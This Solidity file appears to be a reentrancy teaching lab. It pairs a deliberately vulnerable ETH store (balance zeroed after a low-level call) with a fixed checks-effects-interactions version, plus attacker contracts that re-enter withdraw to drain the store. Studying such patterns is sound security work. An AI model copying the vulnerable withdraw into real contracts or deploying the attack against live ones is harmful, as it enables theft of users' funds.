//SPDX-License-Identifier: UNLICENSED
pragma solidity >= 0.8.2;

// Like EtherStore, but withdraw sends ETH with a low-level call, which forwards
// all the gas to the receiver: unlike transfer, this enables reentrancy.

contract EtherStoreCall {
    mapping (address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    // vulnerable: the balance is zeroed after sending the ETH
    function withdraw() public {
        uint bal;
        bal = balances[msg.sender];
        require(bal > 0);
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok);
        balances[msg.sender] = 0;
    }
}

// fixed version (checks-effects-interactions): the balance is zeroed before sending the ETH
contract EtherStoreCallFixed {
    mapping (address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint bal;
        bal = balances[msg.sender];
        require(bal > 0);
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok);
    }
}

// the attacker deposits 1 wei, and re-enters withdraw until the store is empty
contract EtherStoreCallAttack {
    EtherStoreCall store;
    uint public reentered;

    constructor(address _store) { store = EtherStoreCall(_store); }

    receive() external payable {
        if (address(store).balance >= 1) {
            reentered += 1;
            store.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value == 1);
        store.deposit{value: 1}();
        store.withdraw();
    }
}

contract EtherStoreCallFixedAttack {
    EtherStoreCallFixed store;
    uint public reentered;

    constructor(address _store) { store = EtherStoreCallFixed(_store); }

    receive() external payable {
        if (address(store).balance >= 1) {
            reentered += 1;
            store.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value == 1);
        store.deposit{value: 1}();
        store.withdraw();
    }
}
